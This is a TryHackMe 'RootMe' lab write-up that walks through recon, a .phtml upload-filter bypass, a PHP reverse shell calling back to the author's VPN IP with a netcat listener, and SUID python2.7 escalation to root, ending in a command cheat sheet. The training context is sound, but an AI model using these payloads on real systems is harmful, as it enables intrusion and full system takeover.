# RootMe — TryHackMe
 
**Difficulty:** Easy | **Date:** 2026-12-08 | **Target IP:** 10.48.157.160
**Tags:** recon, gobuster, file-upload bypass, reverse shell, SUID privesc
 
## Summary
 
An Apache web server exposes a hidden `/panel` upload form that fails to filter file
extensions. I uploaded a PHP reverse shell as `.phtml` to get a foothold as `www-data`,
then abused a misconfigured SUID `python2.7` binary to escalate to **root**.
 
---
 
## Reconnaissance
 
### Ports and services
 
I started with an nmap service scan:
 
```bash
nmap -sV 10.48.157.160
```
 
`-sV` probes open ports for their service and version info.
 
![nmap service scan](screenshots/01-nmap.png)
 
**Findings:**
 
| Port | Service |
|------|---------|
| 22   | SSH     |
| 80   | HTTP (Apache 2.4.41) |
 
- **Ports open:** 2
- **Apache version:** 2.4.41
- **Port 22 service:** ssh
 
Port 80 being open means there's a website to look at, which is where I focused next.
 
### Directory brute-forcing with Gobuster
 
Gobuster brute-forces a wordlist against the web server to find directories and files
that aren't linked from the homepage.
 
> Gobuster wasn't installed by default, so I installed it with `sudo apt install gobuster`.
 
```bash
gobuster dir -u http://10.48.157.160 -w /usr/share/wordlists/dirb/common.txt
```
 
- `-u` sets the target URL.
- `-w` supplies the wordlist of directory names to try.
- Tip: for a bare IP, don't add `.com` — it's not a public domain.
 
![gobuster results](screenshots/02-gobuster.png)
 
**Found directories (all HTTP 301):** `/css`, `/js`, `/uploads`, `/panel`
 
### Finding the hidden directory
 
"Hidden" means the directory isn't linked from the homepage, but the server still serves
it when you request it by name.
 
Checking each one:
 
- **/css, /js** — standard asset folders (stylesheets, JavaScript). Normal site plumbing.
- **/uploads** — an open directory listing where uploaded files are stored. Empty for now.
- **/panel** — not a plain folder listing or asset dir. It hosts an actual upload form the
  developer left unlinked, assuming no one would find it.
 
**Hidden directory: `/panel/`**
 
---
 
## Getting a Shell
 
Two concepts came up here: **file upload bypass** and the **reverse shell**.
 
### Step 1 — Confirm the upload runs code
 
First I tested whether `/panel` executes what it stores. I uploaded a harmless
`test.phtml` containing:
 
```php
<?php echo "test"; ?>
```
 
Visiting it in `/uploads/` printed `test`, which confirmed two things:
 
1. The server **executes PHP** in uploaded files.
2. The `.phtml` extension **got past the upload filter** (a filter that blocks `.php`
   often misses `.phtml`, which Apache still runs as PHP). This is the **upload bypass**.
 
> **Why `.phtml`?** It's an extension Apache runs as PHP, just like `.php`. Testing with a
> harmless file *before* uploading the real payload is good practice — you prove code
> execution works without firing anything dangerous.
 
### Step 2 — Upload a reverse shell
 
A **reverse shell** makes the *target* connect back to *me*, instead of me connecting to
it. Firewalls usually block incoming connections but allow outgoing ones, so a callback
disguised as normal outbound traffic gets through.
 
I copied the built-in PHP reverse shell and saved it with a `.phtml` extension:
 
```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.phtml
nano shell.phtml
```
 
I edited two lines to point the callback at my own machine:
 
```php
$ip = '192.168.169.6';   // my tun0 (VPN) IP
$port = 1234;            // a port above 1024
```
 
> **Why the tun0 IP?** That's my address on the TryHackMe VPN — the only address the
> target can reach me on.
>
> **Why a port above 1024?** Ports 0–1023 are privileged and need root to open a listener
> on. As a normal user I use anything ≥ 1024, so I chose 1234.
 
![editing the reverse shell](screenshots/03-shell-edit.png)
 
### Step 3 — Listen, then trigger
 
I started a netcat listener:
 
```bash
nc -lvnp 1234
```
 
`-l` listen, `-v` verbose, `-n` no DNS, `-p` port. The listener just waits — nothing
happens until the payload runs.
 
Then I visited the uploaded shell in the browser (`http://10.48.157.160/uploads/shell.phtml`).
**Visiting the file is what executes it**, which fired the callback into my listener.
 
![reverse shell caught](screenshots/04-shell-caught.png)
 
### Step 4 — Confirm and stabilise
 
```bash
whoami    # www-data
```
 
I had a foothold as `www-data`, the low-privilege account the web server runs as.
 
The raw shell was clumsy (no history, no tab-completion, no TTY), so I stabilised it:
 
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
 
This spawns a proper pseudo-terminal, giving a usable shell. It does **not** change my
privileges — it just makes the shell comfortable to work in.
 
### User flag
 
```bash
cat /var/www/user.txt
```
 
```
THM{REDACTED}
```
 
---
 
## Privilege Escalation
 
I had a shell as `www-data`, a weak account. To read root's files I needed to escalate to
**root**, which meant finding something misconfigured in my favour. **SUID** is one of the
most common.
 
### What is SUID?
 
**SUID (Set User ID)** is a flag on a file that makes it run with the permissions of the
file's **owner**, not the user who launched it. Since many system binaries are owned by
root, a SUID binary runs as root even when `www-data` starts it.
 
SUID exists for good reasons — e.g. `passwd` is SUID root so any user can update the
protected password file during that run. It's only dangerous when the **wrong** program
has it: if a SUID-root program can run arbitrary code, that code runs as root too.
 
### Hunting for SUID binaries
 
```bash
find / -perm -4000 2>/dev/null
```
 
- `find /` — search the whole filesystem from the top.
- `-perm -4000` — match files with the SUID bit set.
- `2>/dev/null` — discard "Permission denied" errors (channel 2 = stderr) so only real
  results show.
 
![SUID binaries](screenshots/05-suid.png)
 
### Spotting the odd one out
 
Most of the list is normal and expected: `sudo`, `su`, `passwd`, `chfn`, `chsh`,
`gpasswd`, `newgrp`, `mount`, `umount`, `ping`, `pkexec`, `fusermount`, `ssh-keysign`, and
the dbus/snap/lxc helpers all legitimately need SUID. The `/snap/...` entries are just
duplicates inside snap packages — ignore them.
 
**The weird one: `/usr/bin/python2.7`**
 
Python is a general-purpose language that runs any code you give it. There's no legitimate
reason for it to be SUID root — it was set deliberately for this room. Because it runs
arbitrary code, a SUID-root Python is a direct path to root.
 
> **Method, not memorisation:** run the SUID hunt, cross off the normal system utilities,
> and whatever general-purpose tool is left (python, perl, bash, vim, find, less…) is your
> target. Look up the exact exploit on **GTFOBins** (gtfobins.github.io).
 
### Escalating to root
 
```bash
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```
 
- `os.setuid(0)` — set my user ID to 0 (root). This only works because the SUID bit let
  python keep root's power; a normal python would refuse.
- `os.system("/bin/bash")` — open a shell, now running as root.
 
```bash
whoami    # root
```
 
![root shell](screenshots/06-root.png)
 
### Root flag
 
```bash
cat /root/root.txt
```
 
```
THM{REDACTED}
```
 
---
 
## Lessons Learned
 
- **Every box is two phases: get a foothold, then escalate.** Here: upload bypass → shell
  as `www-data` (foothold), then SUID python → root (escalation). Keeping these separate in
  my head made the whole box clearer.
- **Test before you exploit.** The harmless `test.phtml` proved code execution before I
  uploaded anything dangerous.
- **A reverse shell fires when the file is *run*, not when it's uploaded.** The listener
  sits idle until I visit the file.
- **The callback IP must be my tun0 VPN address** — the one mistake that silently breaks
  everything.
- **Don't memorise SUID lists — recognise what doesn't belong.** General-purpose tools
  with root power are the way up, and GTFOBins has the exact command.
- **A machine blocking ping ≠ down.** Use `nmap -Pn` / `curl -I` to confirm it's alive.
 
## Commands to Remember
 
```bash
# Recon
nmap -sV -Pn <TARGET>                      # service/version scan, skip ping check
gobuster dir -u http://<TARGET> -w /usr/share/wordlists/dirb/common.txt
 
# Upload bypass — PHP-executable extensions when .php is blocked:
#   .phtml  .php3  .php4  .php5  .phar
# Test first:  <?php echo "test"; ?>
 
# Reverse shell
cp /usr/share/webshells/php/php-reverse-shell.php shell.phtml   # edit $ip (tun0) + $port
nc -lvnp 1234                              # listener; then VISIT the file to trigger
python3 -c 'import pty; pty.spawn("/bin/bash")'   # stabilise the shell
 
# Privilege escalation
find / -perm -4000 2>/dev/null             # hunt SUID binaries
# look up the odd one on gtfobins.github.io
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash")'
 
# Reading flags from anywhere (absolute paths)
cat /var/www/user.txt
cat /root/root.txt
```
 
